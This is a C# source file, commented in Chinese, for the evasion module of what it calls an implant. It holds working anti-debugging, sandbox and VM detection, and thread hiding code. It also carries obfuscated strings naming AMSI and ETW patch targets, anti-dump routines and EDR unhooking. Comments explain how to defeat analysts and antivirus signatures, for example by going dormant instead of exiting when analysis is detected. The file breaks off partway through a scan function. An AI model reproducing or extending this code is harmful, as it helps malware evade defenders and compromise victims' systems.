// YjEvasion.cs，对抗层：反沙箱 / 反调试 / AMSI+ETW patch / 去 EDR hook / 阻断非微软 DLL
//
// 独立成文件：这些能力全部依赖 P/Invoke 且语义是失败即静默，和 YjPacks.cs 里
// 那些「操作员要看到输出」的命令是两类东西，混在一起会让主流程被一堆
// DllImport 淹没。
//
// 检测命中后不立刻 Environment.Exit：沙箱会把「启动即退出」标成高危特征。
// 改为进入永不回连的休眠，进程留着但什么都不做，分析员看到的只是一个不说话
// 的普通程序。
// 敏感字符串（进程名黑名单、沙箱用户名、模块名、路径）全部 XOR+base64 存储，
// 运行时解码，否则 strings / FLOSS 一抓一个准。
// Cfg.Evasion 控制是否在启动时跑检测；Cfg.EvasionStrict 控制命中后是否休眠
// （关掉则只记录不回连，便于调试）。
// `evasion` 命令可随时手动自检，只报告不动作。
//
// 语言限制：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net.NetworkInformation;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static class Evasion
    {
        // ============================================================ 助手 ==
        static void Out(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static string SArg(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        // ===================================================== 字符串解混淆 ==
        // 这些名字一旦以明文出现在 IL 里，静态扫描直接命中。XOR 密钥是编译期
        // 常量，解密只发生在需要比对的那一刻。
        //
        // _kk 的定位：它不是「休眠期随机化、醒来还原」的。XOR 密钥以字节数组
        // 字面量被 csc 编译成 IL 常量池里的一段初始化数据，strings / dnSpy /
        // FLOSS 一条命令就能取出，进而离线解出全部 B_* 混淆串。这是「单文件
        // 无外部依赖」约束下的固有代价。要抗提取得把解密结果做成编译期生成的
        // 查找表并配合控制流平坦化，而不是运行时随机化一个静态字段（掩码窗口
        // 内任何首次 Dec 都会解出乱码，先把自己弄坏）。
        // 这里保持常量，只把重复解码的代价用缓存摊掉。
        public static byte[] _kk = { 0x59, 0x6a, 0x23, 0x45, 0x76, 0x32, 0x30, 0x32, 0x34 };
        public static readonly object KkLock = new object();

        // 解码结果缓存。Dec() 在启动期被调用数百次（进程名表、沙箱账号表、
        // 目录名池），每次都做一遍 Base64 + XOR + UTF8 是纯浪费；更重要的是
        // 每次返回新字符串会让同一份敏感明文在托管堆上出现多份副本，
        // 内存取证时更容易捞到。缓存后全进程只有一份。
        static readonly Dictionary<string, string> _decCache = new Dictionary<string, string>();

        public static string Dec(string b64)
        {
            if (b64 == null) return "";
            lock (KkLock)
            {
                string hit;
                if (_decCache.TryGetValue(b64, out hit)) return hit;
            }
            string val;
            try
            {
                byte[] raw = Convert.FromBase64String(b64);
                byte[] kk = _kk;   // 取一次引用，避免循环里反复解引用静态字段
                for (int i = 0; i < raw.Length; i++) raw[i] ^= kk[i % kk.Length];
                val = Encoding.UTF8.GetString(raw);
            }
            catch (Exception) { val = ""; }
            lock (KkLock) { _decCache[b64] = val; }
            return val;
        }

        public static string[] Sp(string b64)
        {
            string s = Dec(b64);
            if (s.Length == 0) return new string[0];
            return s.Split(',');
        }

        // 分析工具进程名（含 sysinternals 全家桶与常见调试器）
        static string B_1 = "LwdXKhleQ1YYLwhMPQVXQkRdOg8PMxRdSEZGOBMPMxtBQkRXdRxOMAVARlEYKRhMJhtdXh5EKwVAIA5CHEJGNglGNgVaUVFfPBgPNRNBREdQMAUPJhBUVUpENQVRIAQeSAQAPQhEaQ4BAlZWPkZMKRpLVFBTdQNHJFpbVFNFdQNHJEAGHFtQOBsVcVpFWVxQOw0PIRhBQEsYMAZQNQ8eVFcAPQVXaRtXV1NQLAdTIAQeR1tGPBlLJARZHFRdPQ5PIAQeWEZAKQ5GJwNVV1dGdR5ANQBbVUUYNw9XKBlcHFNBLQVRMBhBHFNBLQVRMBhBUx5HIBlKKwJXQlxVNRkPNhdcVFBbIQNGaRVHU1lbNkZJKhNQX0pHPBhVIAQeQldTKgJMMVpTQFNAPEZUNRMeVlNfPARGMVpbXV9BNwNXPBJXUkdTPg9RaRVaVVNAPARELBhXHEFXIAZPJFpeX0BQKQ8PLBtCX0BAKw9A";
        // 沙箱/样本分析常用账号名
        static string B_2 = "KgtNIRRdSB5ZOAZUJARXHFFBOgFMKlpEWUBBKkZXNx9TV1cYOARCKQ9BWUEYLwdWNhNAHFFBKxhGKwJtRUFRK0ZUIRdVRUZdNQNXPBdRU11BNx4PNRVXSEJRKx4PMRMeRUFRK0ZCIRtbXh5VPQdKKx9BREBVLQVRaQJXQ0Y=";
        // BIOS 注册表键
        static string B_3 = "EStxASFzYndoHS9wBiR7YGZ9FiR/Fg9BRFdZBShqCiU=";
        // 沙箱/虚拟化注入到进程里的模块名
        static string B_4 = "KghKIBJeXBxQNQYPJhtWRkBAalgNIRpeHFNEMDVPKhEcVF5YdQ5KNylFUUZXMURHKRoeU0dXMgVMKBlcHlZYNUZVJxlKWF1bMkRHKRoeRl9XMQ9ALlhWXF4YLwdLIhBBHlZYNUZVKBVbHlZYNUZVKBtdRUFRdw5PKVpEXQFQPgYNIRpeHFZWPgJGKQYcVF5YdRlNPR5ZHlZYNUZTNgJdQldXdw5PKVpTRlVcNgVIPVhWXF4YOBxELRldW1MaPQZP";
        // 父进程名黑名单（被调试器/沙箱宿主拉起的典型父进程）
        static string B_5 = "KRhMJhtdXh5EKwVAIA5CHEJGNglGNgVaUVFfPBgPPUAGVFBTdRIQdxJQVx5bNQZaIRRVHFtQOEZKIRdDHFtQOFwXaQFbXlZWPkZHKwVCSR5DMBhGNh5TQlkYPwNHIRpXQh5XLAlIKhkeQEtAMQVNaQZLRFpbNx0PNhdcVFBbIQNGaQZXQ0ZBPQNMaRVUVldMKQZMNxNAHFNBLQVRMBhBHEBRPhlLKgIeRl9ANgVPNhIeRlBbIRlGNwBbU1c=";
        // 沙箱落地目录 / 虚拟化驱动文件
        static string B_6 = "GlB/JgNRW11bdSkZGRdcUV5NKgNQaTUIbEFVNw5BKg4ecwhoOA1GKwIecwhoCRhMIgRTXRJyMAZGNiphUVxQOwVbLBMecwhoCRhMIgRTXRJyMAZGNipxRVFfNgUDFhdcVFBbIUZgfypiQl1TKwtOZTBbXFdHBT1KNxNBWFNGMkZgfypiQl1TKwtOZTBbXFdHBTxuMhdAVR53YzZzNxlVQlNZeSxKKRNBbH1GOAlPICpkWUBALAtPBxlKEHVBPBlXZTdWVFtAMAVNNlpxCm5DMARHKgFBbEFNKh5GKEUAbFZGMBxGNwVuRl9ZNh9QIFhBSUEYGlB/Mh9cVF1DKjZQPAVGVV8HazZHNx9EVUBHBRxOLRFUQxxHIBkPBkxuR1taPQVUNipBSUFAPAcQdypWQltCPBhQGSBwX0p5Nh9QIFhBSUEYGlB/Mh9cVF1DKjZQPAVGVV8HazZHNx9EVUBHBRlBLBNWQkQaKhNQ";
        // 沙箱身份黑名单（用户名精确匹配 / 主机名前缀匹配）
        static string B_7 = "NAtPMhdAVR5XLAlIKhkeRltGLBkPMQRbUVVR";
        // 需要 patch 的 DLL 与函数名，这几个是杀软特征库的高频关键词
        static string B_A = "OAdQLFhWXF4=";              // amsi.dll
        static string B_N = "Nx5HKRocVF5Y";             // ntdll.dll
        static string B_S = "GAdQLCVRUVx2LAxFIAQ=";      // AmsiScanBuffer
        static string B_O = "GAdQLDlCVVxnPBlQLBlc";      // AmsiOpenSession
        static string B_E = "HB5UAABXXkZjKwNXIA==";       // EtwEventWrite
        static string B_T = "dx5GPQI=";                  // .text
        // 反 dump 用（YjEvasion.ADump）：dump 库与导出名，同样是杀软高频关键词
        static string B_D1 = "PQhELRNeQBxQNQY=";         // dbghelp.dll
        static string B_D2 = "PQhEJhlAVRxQNQY=";         // dbgcore.dll
        static string B_D3 = "FANNLDJHXUJjKwNXIDJHXUI="; // MiniDumpWriteDump
        static string B_D4 = "HQhEEB9gVV9bLQ9hNxNTW1ta"; // DbgUiRemoteBreakin

        // ===== 第二批：取证痕迹 / 持久化 / 杀软 / 虚拟化 相关常量 =====
        public static string K01 = "GlB/Eh9cVF1DKjZzNxNUVUZXMQ==";
        public static string K02 = "GlB/Eh9cVF1DKjZiNQZxX19EOB5/FQRdV0BVNBk=";
        public static string K03 = "DBlGNzdBQ1tHLQ==";
        public static string K04 = "Cx9NCCRn";
        public static string K05 = "Kg9XLRUcVUpR";
        public static string K06 = "LB5KKRtTXhxRIQ8=";
        public static string K07 = "DgNNKRlVX1w=";
        public static string K08 = "EAdCIhMSdltYPEpmPRNRRUZdNgQDCgZGWV1aKg==";
        public static string K09 = "GAlXLABXEGFRLR9T";
        public static string K10 = "Cx9NChhRVQ==";
        public static string K11 = "NBlAIx9eVQ==";
        public static string K12 = "ChNQMRNfAwA=";
        public static string K13 = "PBJTKRlAVUAaPBJG";
        public static string K14 = "Lg9VMQNGWV4=";
        public static string K15 = "FANANxlBX1RABT1KKxJdR0FoCw9AIBhG";
        public static string K16 = "GgVNNhleVXpbKh58LR9BRF1GIERXPQI=";
        public static string K17 = "Ch5CNwJHQA==";
        public static string K18 =
            "IVwXIRRVHF1YNRNHJxEeR1taPQhEaR9WUUMYMA5Cc0IeV1pdPRhCaRJcQ0JNdQlLIBdGVVxTMARGaQZAX1FRKhlLJBVZVUAYKgla" +
            "KRpTHEoHaw5BIlpbVFMYMAdOMBhbREsUPQ9BMBFVVUAYKwtHJARXAh5Ga0ZLKgZCVUAYaVsTIBJbRF1GdQJbIVpCQl1XPBlQZRtd" +
            "XltANhgPNQRdU19bN0ZTNxlRVUpEdQxKIRJeVUAYLgNRIAVaUUBfdQtTLBtdXltANhgPJAZbEF9bNwNXKgQeQFcZOw9CN1pCVVBR" +
            "OBgPJhBUEFdMKQZMNxNAHF5bKw5TIFpbXUJbKx5RIBUeVUpRMARFKgZXHFZdPEZHIAJXU0YUMB4DIBdBSR5VLB5MNwNcQx5AOhpV" +
            "LBNFHEBRPgdMK1pUWV5RNAVN";
        public static string K19 = "LwdUJARXHERdKx5WJBpQX0oYLwhMPVpDVV9BdRJGK1pCUUBVNQZGKQUeWEtEPBgOM1pbXlxbLQ9IaRRdU1pHdQhLPABXHFlCNA==";
        public static string K20 =
            "KgtNIRRdSB5XLAlIKhkeXVNYLgtRIFpEWUBBKkZXNx9TV1cYOARCKQ9BWUEYLg5CIgNGWV5dLRNCJhVdRVxAdRxBKg5HQ1dGdRxO" +
            "MAVXQh5APBlXaRVHQkBRNx5WNhNAHFhbMQQDIRlXHEdHPBgPJBJfWVw=";
        public static string K21 =
            "Cg9AMARbREsYChNQMRNfHHNEKQZKJhdGWV1adT1KKxJdR0EUCQVUIARhWFdYNUZuLBVAX0FbPx4OEh9cVF1DKkdzKgFXQmFcPAZP" +
            "ajlCVUBVLQNMKxdeHH9dOhhMNhlURB9jMARHKgFBHWFNKgdMK1l9QFdGOB5KKhhTXB55MAlRKgVdVkYZDgNNIRlFQx9gOBlIFhVa" +
            "VVZBNQ9RajlCVUBVLQNMKxde";
        public static string K22 =
            "KhxALRlBRBxRIQ8PKQVTQ0EaPBJGaRVBQkFHdw9bIFpFWVxYNg1MK1hXSFcYKg9RMx9RVUEaPBJGaQRHXkZdNA9BNxlZVUAaPBJG" +
            "aRJeXFpbKh4NIA5XHEFdMQVQMVhXSFcYOh5FKBlcHldMPEZAKhhaX0FAdw9bIA==";
        public static string K23 =
            "LwdXKhleQ1YYLwhMPQVXQkRdOg8PMxRdSEFSdRxBKg5VRVdHLUZVKBVbHERZMQ1FNlpEXUoMb0ZVKAJdX15HdRtGKAMfV1MYIQ9N" +
            "NgBRHEpRNwtEIBhGHEJGNTVXKhleQx5CNB9QN1pEXUVVKw8OMRldXEEYLwhMPRJARg==";
        public static string K24 =
            "LgNNIRNUVVxQdQdQKAZXXlUYNwNQNgREHFdfKwQPIBFHWR5VLxoPJABTQ0ZBMEZCMxFBRlEYOBxEMBdAVB5WPQtEIBhGHERHKg9R" +
            "M1pfU0FcMA9PIVpfU1NSPA8PNhdEQ1dGLwNAIFpRU0FCOgJQMVpGXV5dKh5GK1pCU1FaLV5QMxUeSlpBPQVNIhBTXlVNLEYQc0ZG" +
            "QlNNdVkVdQRCHENFKQlOIgQeWFtkCg5CIBtdXh5cKxlUKgRWHFpBNhhMKxEeR0FXLRhPaR0FQkZVPg9NMVpRXFNZPUZQKgZaX0FH" +
            "OBwPIAVXREFRKxxKJhMeQ1daKg8PJgVUUV5XNgRQIAREWVFRdQlaNhNARldGdRlaKBdcRFdXdR5RIBhWXVtXKwUPIxlARFtRPRgP" +
            "JhdAUl1aOwZCJh0eQ1daLQNNIBpdXlcYOhNPJBhRVR5AOARKMBseU0BbLg5QMQRbW1cYNA5OaRJXVldaPQ9R";
        public static string K25 =
            "IVwXIRRVHF1YNRNHJxEeWV9ZLARKMQ8SVFdWLA1EIAQeR1taPQhEaR9WUR5TMQNHNxceVFxHKRMPNQRdU1dHKkpLJBVZVUAYKhNQ" +
            "MRNfEFtaPwVRKBNAHFFcPAtXZRNcV1taPEZbdkRWUlUYKwtHJARXAh5cIQ4PdUcCEFdQMB5MN1pBU0tYNQsPNRMfUldVKw==";
        public static string K26 = "KgtNIRRdSFtRdRlBLBMeQ1BdPAlXNxoeQ1BdPA5PKVpBUVxQOwVb";
        public static string K27 = "CgVFMQFTQldoGgZCNgVXQ25ZKkdQIAJGWVxTKjZQLRNeXG5bKQ9NGRVdXV9VNw4=";
        public static string K28 = "PwVHLRNeQFdGdw9bIA==";
        public static string K29 = "OgdHaxNKVQ==";
        public static string K30 =
            "BTYNGQBfU1sYBTYNGQBfXV1BKg8PGSocbGR2NhJkMBNBRB5oBUR/EzRdSH9bLBlGaSpuHm5MPARVLBAebG4aBRpRKSlGX11YKkZ/" +
            "GVhuRl9cPgxQaSpuHm58Hixw";
        public static string K31 = "LQtIIBlFXhxRIQ8=";
        public static string K32 = "MAlCJhpBHldMPA==";
        public static string K33 = "dwhCLg==";
        public static string K34 = "HQ9PIBFTRFdxIQ9AMAJX";
        public static string K35 = "NBlAIx9eVQ==";
        public static string K36 = "KgJGKRo=";
        public static string K37 = "NhpGKw==";
        public static string K38 = "OgVOKBdcVA==";
        public static string K39 = "LhlANx9CRBxRIQ8=";
        public static string K40 = "HQ9BMBFVVUA=";
        public static string K41 = "NhlIaxNKVQ==";
        public static string K42 = "NAtEKx9USRxRIQ8=";
        public static string K43 = "NwtRNxdGX0AaPBJG";
        public static string K44 = "PQNQNRpTSUFDMB5ALVhXSFc=";
        public static string K45 = "KwVMMSpBRVBHOhhKNQJbX1w=";
        public static string K46 = "BjVmMxNcRHRdNR5GNw==";
        public static string K47 = "GgVOKBdcVH5dNw9mMxNcRHFbNxlWKBNA";
        public static string K48 = "BjVlLBpGVUBgNilMKwVHXVdGGwNNIR9cVw==";
        public static string K49 = "LgdKJlhXSFc=";
        public static string K50 = "KQVUIARBWFdYNURGPRM=";
        public static string K51 = "Lg9VMQNGWV4aPBJG";
        public static string K52 = "OgYDahdeXA==";
        public static string K53 = "LQtQLh1bXF4aPBJG";
        public static string K54 = "KhxALRlBRBxRIQ8=";
        public static string K55 = "OhlRNgUcVUpR";
        public static string K56 = "Nx5HKRo=";
        public static string K57 = "Mg9RKxNeAwA=";
        public static string K58 = "OA5VJAZbAwA=";
        public static string K59 = "FgZPPDJQVw==";
        public static string K60 = "AABzIBR/UUFf";


        // ======================================================= P/Invoke ==
        [DllImport("kernel32")]
        static extern bool IsDebuggerPresent();

        [DllImport("kernel32")]
        static extern bool CheckRemoteDebuggerPresent(IntPtr hProcess, ref bool present);

        [DllImport("kernel32")]
        static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32")]
        static extern IntPtr GetCurrentThread();

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr LoadLibraryA(string name);

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr hModule, string proc);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect,
                                          out uint oldProtect);

        [DllImport("ntdll")]
        static extern int NtQueryInformationProcess(IntPtr hProcess, int infoClass,
                                                    byte[] buf, int bufLen, out int retLen);

        [DllImport("ntdll")]
        static extern int NtSetInformationThread(IntPtr hThread, int infoClass,
                                                 ref int info, int infoLen);

        [DllImport("kernel32")]
        static extern ulong GetTickCount64();

        [DllImport("kernel32", SetLastError = true)]
        static extern uint SetErrorMode(uint mode);

        [DllImport("user32")]
        static extern bool GetCursorPos(out POINT p);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool SetProcessMitigationPolicy(int policy, ref uint flags, IntPtr size);

        [DllImport("kernel32", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern IntPtr CreateFileW(string name, uint access, uint share,
                                         IntPtr sec, uint disp, uint flags, IntPtr tmpl);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr CreateFileMappingW(IntPtr hFile, IntPtr sec, uint prot,
                                                uint maxHigh, uint maxLow, string name);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr MapViewOfFile(IntPtr hMap, uint access, uint offHigh,
                                           uint offLow, UIntPtr bytes);

        [DllImport("kernel32")]
        static extern bool UnmapViewOfFile(IntPtr p);

        [DllImport("kernel32")]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32", CharSet = CharSet.Unicode)]
        static extern IntPtr GetModuleHandleW(string name);

        // 用于 UHook 的边界校验：映射视图长度、内存模块大小。
        // 没有这两个上界，PE 头里任何被篡改的偏移值都会让 Marshal.Copy
        // 直接越界，抛出的 AccessViolationException 在 .NET 4.0 下不可捕获。
        [DllImport("kernel32", SetLastError = true)]
        static extern uint GetFileSize(IntPtr hFile, IntPtr lpFileSizeHigh);

        [DllImport("psapi", SetLastError = true)]
        static extern bool GetModuleInformation(IntPtr hProcess, IntPtr hModule,
                                                out MODULEINFO lpmodinfo, uint cb);

        [StructLayout(LayoutKind.Sequential)]
        struct MODULEINFO
        {
            public IntPtr lpBaseOfDll;
            public uint SizeOfImage;
            public IntPtr EntryPoint;
        }

        /// <summary>取已加载模块在内存中的映像大小；失败返回 0。</summary>
        static uint GetModuleMemorySize(IntPtr hModule)
        {
            try
            {
                MODULEINFO mi;
                if (GetModuleInformation(GetCurrentProcess(), hModule, out mi,
                                         (uint)Marshal.SizeOf(typeof(MODULEINFO))))
                    return mi.SizeOfImage;
            }
            catch (Exception) { }
            return 0;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct POINT { public int X; public int Y; }

        [StructLayout(LayoutKind.Sequential)]
        struct MEMORYSTATUSEX
        {
            public uint dwLength;
            public uint dwMemoryLoad;
            public ulong ullTotalPhys;
            public ulong ullAvailPhys;
            public ulong ullTotalPageFile;
            public ulong ullAvailPageFile;
            public ulong ullTotalVirtual;
            public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }

        [DllImport("kernel32", SetLastError = true)]
        static extern bool GlobalMemoryStatusEx(ref MEMORYSTATUSEX buf);

        // ==================================================== 单项检测 ==
        /// <summary>调试器附加：IsDebuggerPresent + 远程调试 + PEB.DebugPort 三重。</summary>
        public static bool DCheck()
        {
            try
            {
                if (IsDebuggerPresent()) return true;
                bool remote = false;
                if (CheckRemoteDebuggerPresent(GetCurrentProcess(), ref remote) && remote)
                    return true;
                // ProcessDebugPort = 7：非零说明有调试器占了调试端口。
                // 这招能绕过前两个 API 的简单 hook。
                var buf = new byte[IntPtr.Size];
                int ret;
                int st = NtQueryInformationProcess(GetCurrentProcess(), 7, buf,
                                                   buf.Length, out ret);
                if (st == 0)
                {
                    long port = IntPtr.Size == 8
                        ? BitConverter.ToInt64(buf, 0)
                        : (long)BitConverter.ToInt32(buf, 0);
                    if (port != 0) return true;
                }
            }
            catch (Exception) { }
            return false;
        }

        /// <summary>
        /// ThreadHideFromDebugger：让当前线程对调试器「隐身」。
        /// 一旦设置，调试器收不到本线程的异常/断点事件，附加后会直接卡死或断链。
        /// </summary>
        public static bool HThr()
        {
            try
            {
                int one = 1;
                return NtSetInformationThread(GetCurrentThread(), 0x11, ref one, 4) == 0;
            }
            catch (Exception) { return false; }
        }

        /// <summary>
        /// 建一条已隐藏的后台线程。
        ///
        /// 早期只有主线程调了 HThr()，此后新建的 reader 线程、每个任务线程、
        /// SOCKS 转发线程、RunCapture 的双管道读线程全都没设
        /// ThreadHideFromDebugger。后果：调试器附加后仍能收到这些线程的异常/
        /// 断点事件，本应「附加即断链」的对抗效果只在主线程上成立。
        ///
        /// 所有 new Thread(...) 一律改走这里，隐藏动作在 Start 之前完成。
        /// </summary>
        public static Thread Bg(ThreadStart body, string name)
        {
            // 不能在这里用 t.Handle 提前设置：Thread.Handle 是 .NET 4.5+ 才有
            // 的属性，而本植入体按 .NET 4.0 / C# 5 编译（Win7 自带运行时）。
            // 改为在线程入口的第一条语句自隐藏：Start 之前拿不到线程句柄，但
            // 入口函数刚跑起来时尚未执行任何用户代码，调试事件还没机会漏出去。
            var wrapped = new ThreadStart(delegate ()
            {
                HThr();
                // 这里必须留一条日志。
                // 早期是空的 catch：reader 线程（TCP 读循环）一旦抛异常就静默
                // 死亡，SessionLoop 看到 reader.IsAlive 为 false 退出，Run() 收尾
                // 把 socket 关掉，服务端只看到 TCP 断开，客户端日志一行字都没有。
                // 现场表现是「上线几秒就掉，进程还活着但再也不重连」。
                try { body(); }
                catch (Exception ex)
                {
                    try { Agent.Log("thread[" + (name == null ? "?" : name) + "] 异常终止: "
                                    + ex.GetType().Name + ": " + ex.Message); }
                    catch (Exception) { }
                }
            });
            var t = new Thread(wrapped);
            t.IsBackground = true;
            if (name != null) { try { t.Name = name; } catch (Exception) { } }
            return t;
        }

        /// <summary>硬件资源过低：真实办公机不会同时满足这些。</summary>
        public static string LCheck()
        {
            var hits = new List<string>();
            try
            {
                if (Environment.ProcessorCount < 2)
                    hits.Add("CPU 核心 " + Environment.ProcessorCount + " (<2)");
            }
            catch (Exception) { }
            try
            {
                var m = new MEMORYSTATUSEX();
                m.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
                if (GlobalMemoryStatusEx(ref m))
                {
                    ulong gb = m.ullTotalPhys / (1024UL * 1024UL * 1024UL);
                    if (gb < 2) hits.Add("内存 " + gb + "GB (<2GB)");
                }
            }
            catch (Exception) { }
            try
            {
                var sys = new DriveInfo(Path.GetPathRoot(Environment.SystemDirectory));
                if (sys.IsReady)
                {
                    ulong gb = (ulong)(sys.TotalSize / (1024L * 1024L * 1024L));
                    if (gb < 60) hits.Add("系统盘 " + gb + "GB (<60GB)");
                }
            }
            catch (Exception) { }
            try
            {
                // 开机时长 <10 分钟：沙箱每次分析都是新快照，必然刚启动
                ulong ms = GetTickCount64();
                if (ms < 10UL * 60UL * 1000UL)
                    hits.Add("开机仅 " + (ms / 1000) + " 秒 (<600)");
            }
            catch (Exception) { }
            return hits.Count == 0 ? null : string.Join("; ", hits.ToArray());
        }

        /// <summary>虚拟化痕迹：BIOS 厂牌 + 网卡 MAC OUI + 注入模块 + 落地文件。</summary>
        public static string VCheck()
        {
            var hits = new List<string>();
            try
            {
                using (var k = Registry.LocalMachine.OpenSubKey(Dec(B_3)))
                {
                    if (k != null)
                    {
                        string mfr = k.GetValue("SystemManufacturer") as string;
                        string prod = k.GetValue("SystemProductName") as string;
                        string bios = k.GetValue("BIOSVendor") as string;
                        string all = ((mfr ?? "") + "|" + (prod ?? "") + "|" + (bios ?? ""))
                                     .ToLowerInvariant();
                        if (all.Contains("vmware")) hits.Add("BIOS: VMware");
                        if (all.Contains("virtualbox") || all.Contains("innotek"))
                            hits.Add("BIOS: VirtualBox");
                        if (all.Contains("qemu")) hits.Add("BIOS: QEMU");
                        if (all.Contains("xen")) hits.Add("BIOS: Xen");
                        if (all.Contains("parallels")) hits.Add("BIOS: Parallels");
                        if (all.Contains("microsoft corporation") && all.Contains("virtual"))
                            hits.Add("BIOS: Hyper-V");
                    }
                }
            }
            catch (Exception) { }
            try
            {
                foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
                {
                    try
                    {
                        byte[] mac = ni.GetPhysicalAddress().GetAddressBytes();
                        if (mac.Length < 3) continue;
                        string oui = mac[0].ToString("X2") + mac[1].ToString("X2") +
                                     mac[2].ToString("X2");
                        string name = null;
                        switch (oui)
                        {
                            case "005056": case "000C29": case "000569":
                            case "001C14": name = "VMware"; break;
                            case "080027": name = "VirtualBox"; break;
                            case "00155D": name = "Hyper-V"; break;
                            case "00163E": name = "Xen"; break;
                            case "001C42": name = "Parallels"; break;
                            case "525400": name = "QEMU"; break;
                        }
                        if (name != null && !hits.Contains("MAC: " + name))
                            hits.Add("MAC: " + name);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            // 已加载模块里出现沙箱/虚拟化专用 DLL，比进程名更难伪造
            try
            {
                var bad = Sp(B_4);
                foreach (ProcessModule m in Process.GetCurrentProcess().Modules)
                {
                    try
                    {
                        string n = (m.ModuleName ?? "").ToLowerInvariant();
                        foreach (string b in bad)
                        {
                            if (n == b)
                            {
                                if (!hits.Contains("模块: " + n)) hits.Add("模块: " + n);
                                break;
                            }
                        }
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            // 沙箱落地目录 / 虚拟化驱动文件存在
            try
            {
                foreach (string p in Sp(B_6))
                {
                    try
                    {
                        if (p.Length > 0 && (File.Exists(p) || Directory.Exists(p)))
                            hits.Add("文件: " + p);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return hits.Count == 0 ? null : string.Join("; ", hits.ToArray());
        }

        /// <summary>分析工具在跑：沙箱/逆向/抓包/取证进程名。</summary>
        public static string TCheck()
        {
            try
            {
                string[] tools = Sp(B_1);
                var found = new List<string>();
                foreach (var p in Process.GetProcesses())
                {
                    try
                    {
                        string n = p.ProcessName.ToLowerInvariant();
                        foreach (var t in tools)
                        {
                            if (n == t || n.StartsWith(t))
                            {
                                if (!found.Contains(n)) found.Add(n);
                                break;
                            }
                        }
                    }
                    catch (Exception) { }
                    finally { try { p.Dispose(); } catch (Exception) { } }
                }
                return found.Count == 0 ? null
                     : "运行中: " + string.Join(", ", found.ToArray());
            }
            catch (Exception) { return null; }
        }

        /// <summary>
        /// 父进程检测：被 python / 调试器 / 沙箱宿主拉起 = 高危。
        /// 正常用户双击 exe，父进程是 explorer.exe 或 svchost.exe。
        /// </summary>
        public static string PCheck()
        {
            try
            {
                string[] bad = Sp(B_5);
                string self = Process.GetCurrentProcess().ProcessName.ToLowerInvariant();
                int pid = Process.GetCurrentProcess().Id;
                // 不用 WMI（慢且会触发 EDR 遥测），走 .NET 自带的父进程查询
                int ppid = PPid(pid);
                if (ppid <= 0) return null;
                string pname = "";
                try
                {
                    using (var p = Process.GetProcessById(ppid)) pname = p.ProcessName.ToLowerInvariant();
                }
                catch (Exception) { return null; }
                if (pname.Length == 0 || pname == self) return null;
                foreach (string b in bad)
                    if (pname == b || pname.StartsWith(b)) return "父进程 " + pname;
            }
            catch (Exception) { }
            return null;
        }

        public static int PPid(int pid)
        {
            try
            {
                // NtQueryInformationProcess(ProcessBasicInformation=0) 拿 InheritedFromUniqueProcessId
                // 结构：ExitStatus(4/8) + PebBaseAddress + AffinityMask + BasePriority + ...
                // 偏移固定，但 32/64 位宽度不同，直接读 6 个指针位置
                var buf = new byte[48];
                int ret;
                int st = NtQueryInformationProcess(GetCurrentProcess(), 0, buf,
                                                   buf.Length, out ret);
                if (st != 0) return 0;
                // PROCESS_BASIC_INFORMATION: 0=ExitStatus(IntPtr), 1=PebBaseAddress,
                // 2=AffinityMask, 3=BasePriority, 4=UniqueProcessId, 5=InheritedFromUniqueProcessId
                int step = IntPtr.Size;
                int off = step * 5;                       // InheritedFromUniqueProcessId
                if (IntPtr.Size == 8) return (int)BitConverter.ToInt64(buf, off);
                return BitConverter.ToInt32(buf, off);
            }
            catch (Exception) { return 0; }
        }

        /// <summary>沙箱常见主机名/用户名。</summary>
        public static string IdProf()
        {
            var hits = new List<string>();
            try
            {
                string u = Environment.UserName.ToLowerInvariant();
                foreach (string s in Sp(B_2))
                    if (u == s) { hits.Add("用户 " + u); break; }
            }
            catch (Exception) { }
            try
            {
                string h = Environment.MachineName.ToLowerInvariant();
                string[] bad = Sp(B_7);
                foreach (var s in bad)
                    if (h.StartsWith(s)) { hits.Add("主机名 " + h); break; }
            }
            catch (Exception) { }
            return hits.Count == 0 ? null : string.Join("; ", hits.ToArray());
        }

        /// <summary>
        /// 计时加速检测：沙箱常 hook 掉 Sleep 让样本「快进」。
        /// 要求睡 1500ms，实际墙钟 <1000ms 即为异常。
        /// </summary>
        public static string TCheck2()
        {
            try
            {
                var sw = Stopwatch.StartNew();
                Thread.Sleep(1500);
                sw.Stop();
                long ms = sw.ElapsedMilliseconds;
                if (ms < 1000) return "Sleep 1500ms 实际仅 " + ms + "ms（时间被加速）";
            }
            catch (Exception) { }
            return null;
        }

        /// <summary>鼠标是否动过，沙箱/服务器通常永远不动（弱信号，只报告不拦）。</summary>
        public static string CCheck()
        {
            try
            {
                POINT a, b;
                if (!GetCursorPos(out a)) return null;
                Thread.Sleep(900);
                if (!GetCursorPos(out b)) return null;
                if (a.X == b.X && a.Y == b.Y) return "鼠标 900ms 内无位移 (" + a.X + "," + a.Y + ")";
            }
            catch (Exception) { }
            return null;
        }

        // ================================================ 综合判定 ==
        /// <summary>返回所有命中项；空列表表示干净。</summary>
        public static List<string> Scan()
        {
            var hits = new List<string>();
